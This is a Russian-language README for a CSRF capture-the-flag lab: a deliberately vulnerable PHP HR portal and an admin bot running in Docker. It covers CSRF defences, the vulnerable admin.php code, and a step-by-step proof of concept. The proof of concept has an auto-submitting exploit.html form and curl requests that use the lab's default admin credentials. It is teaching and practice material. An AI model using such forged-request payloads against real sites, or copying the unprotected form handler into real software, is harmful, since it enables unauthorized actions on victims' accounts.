# CSRF в системе заявок

## Описание уязвимости

**CSRF (Cross-Site Request Forgery)** - межсайтовая подделка запроса. Уязвимость возникает, когда веб приложение изменяет данные системы без проверки того, что запрос инициирован самим пользователем, а не сторонним сайтом.

**Причина уязвимости** - отсутствие CSRF токенов в формах и отсутствие проверки заголовков `Origin` или `Referer` на сервере.

### Последствия

- Злоумышленник создаёт страницу со скрытой формой
- При открытии страницы жертвой форма автоматически отправляется от её имени
- Атакующий может одобрить свою заявку или выполнить любое другое действие от имени администратора

---

## Способы защиты

### 1. CSRF-токены
```php
$_SESSION['csrf_token'] = bin2hex(random_bytes(32));

<input type="hidden" name="csrf_token" value="<?php echo $_SESSION['csrf_token']; ?>">

// Проверка на сервере:
if ($_POST['csrf_token'] !== $_SESSION['csrf_token']) {
    die('CSRF атака!');
}
```

### 2. Проверка Referer/Origin
```php
$referer = $_SERVER['HTTP_REFERER'] ?? '';
if (strpos($referer, 'omnicorp.internal') === false) {
    die('Доступ запрещён');
}
```

### 3. SameSite cookies
```php
setcookie('session', $value, [
    'samesite' => 'Strict',
    'httponly' => true
]);
```

## Запуск

### Требования
- Docker Toolkit
- Docker Compose

### Быстрый старт
```bash
git clone https://github.com/validverify/csrf-ctf.git
cd csrf-ctf
docker-compose up --build
```


## Переменные окружения (.env)

| Переменная | Описание | По умолчанию |
|:---|:---|:---|
| FLAG | Флаг задания | practice{csrf_ctf} |
| WEB_PORT | Внешний порт приложения | 8080 |
| ADMIN_USERNAME | Логин администратора | hr_manager |
| ADMIN_PASSWORD | Пароль администратора | hr123 |
| ATTACKER_IP | IP машины атакующего (для Docker extra_hosts) | 192.168.99.1 |
| WEB_INTERFACE_BOT_PORT | Порт Flask-интерфейса бота | 5000 |


## Архитектура

```
csrf-ctf/
├── docker-compose.yml       # Оркестрация контейнеров
├── .env                     # Переменные окружения
├── Dockerfile.web
├── Dockerfile.bot
├── web/
│   ├── index.php            # Главная страница
│   ├── login.php            # Авторизация
│   ├── register.php         # Регистрация новых пользователей
│   ├── profile.php          # Профиль
│   ├── admin.php            # Панель администратора
│   ├── logout.php           # Выход
│   └── db.php               # Работа с данными
└── bot/
    ├── bot.py               # Бот администратор
    └── requirements.txt     # Python зависимости
```

**Компоненты:**
- **web** - уязвимое PHP приложение, HR портал для подачи заявок
- **bot** - бот, авторизованный как администратор на `http://web:80`. Принимает ссылки через Flask на порту 5000 и открывает их в своем браузере.

## Уязвимое место

Форма одобрения заявок в `admin.php` не содержит CSRF токена:

```php
<form method="POST" style="display: inline;">
    <input type="hidden" name="request_id" value="<?php echo $req['id']; ?>">
    <button type="submit" name="approve" class="btn btn-green">✅</button>
</form>
```

Обработчик не проверяет происхождение запроса:

```php
if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_POST['approve'])) {
    $request_id = $_POST['request_id'] ?? '';
    if ($request_id && approve_request($request_id)) {
        $message = 'Заявка одобрена';
    }
}
```

*Далее будут присутствовать:* 

*DOCKER_MACHINE_IP - IP адрес машины Докер(bash > docker-machine ip)*

*INTERNAL_MACHINE_IP - IP адрес внешней(основной) машины(host.docker.internal)*

## Proof of Concept

### Шаг 1 - Регистрация и создание заявки

1. Открыть `http://DOCKER_MACHINE_IP:8080/register.php`
2. Зарегистрировать аккаунт
3. На странице *Мои заявки* создать заявку, заполнив причину
4. Скопировать *ID* заявки из появившейся карточки

> Рядом с заявкой есть кнопка **«✅ Одобрить заявку»**. Нажмите её при открытых инструмента разработчика
> Вкладка Network - POST-запрос на `admin.php` с параметрами `request_id` и `approve`.
> Обычный пользователь получит редирект из-за отсуствия прав, но структура запроса будет видна.

---

### Шаг 2 - Создать CSRF эксплоит

Создать файл `exploit.html`, подставив ID своей заявки:

```html
<!DOCTYPE html>
<html>
<head><title>Loading...</title></head>
<body>
    <!-- action указывает на внутренний адрес, где авторизован браузер бота -->
    <form id="csrf" action="http://web:80/admin.php" method="POST">
        <input type="hidden" name="request_id" value="ID_ЗАЯВКИ">
        <input type="hidden" name="approve" value="1">
    </form>
    <script>document.getElementById('csrf').submit();</script>
</body>
</html>
```

> `action` указывает на `http://web:80` — это внутреннее Docker имя сервиса, именно там авторизован браузер бота. Подсказка об этом есть на странице "Мои заявки".


### Шаг 3 - Поднять HTTP-сервер

```bash
python -m http.server 8000
```

---

### Шаг 4 - Узнать свой IP

Бот работает внутри Docker, поэтому `localhost` ему недоступен - нужен реальный IP машины:

```bash
# Linux / macOS
hostname -I

# Windows (PowerShell)
ipconfig
```

---

### Шаг 5 - Отправить ссылку боту

На странице `http://DOCKER_MACHINE_IP:8080/profile.php` прокрутить вниз до раздела
*"Отправить ссылку HR-менеджеру"* и вставить:

```
http://MACHINE_IP:8000/exploit.html
```

Бот откроет ссылку в своём браузере - страница отправит POST запрос от имени администратора.

---

### Шаг 6 - Получить флаг

Обновить страницу `http://DOCKER_MACHINE_IP:8080/profile.php`. Заявка сменит статус на *"Одобрена"* и появится флаг.

---

## ВАРИАНТ 2: прямой POST без бота

```bash
# Авторизоваться и сохранить куки
curl -c cookies.txt -X POST http://localhost:8080/login.php \
     -d "username=hr_manager&password=hr123"

# Одобрить заявку напрямую
curl -b cookies.txt -X POST http://localhost:8080/admin.php \
     -d "request_id=СЮДА_ID_ЗАЯВКИ&approve=1"
```

---

## Почему атака работает

+ Нет CSRF-токена в форме. Запрос можно подделать с любого сайта
+ Нет проверки `Origin`/`Referer`, сервер не отличает легитимный запрос от подделки
+ `SameSite` у куки не выставлен, браузер автоматически прикрепляет сессионную куку к любому запросу на `web:80`

---

## Примечания для Docker Toolbox (Windows)

```bash
# Узнать IP виртуальной машины
docker-machine ip default

# Проверить связь с хостом изнутри контейнера
docker exec -it csrf_bot ping host.docker.internal
```
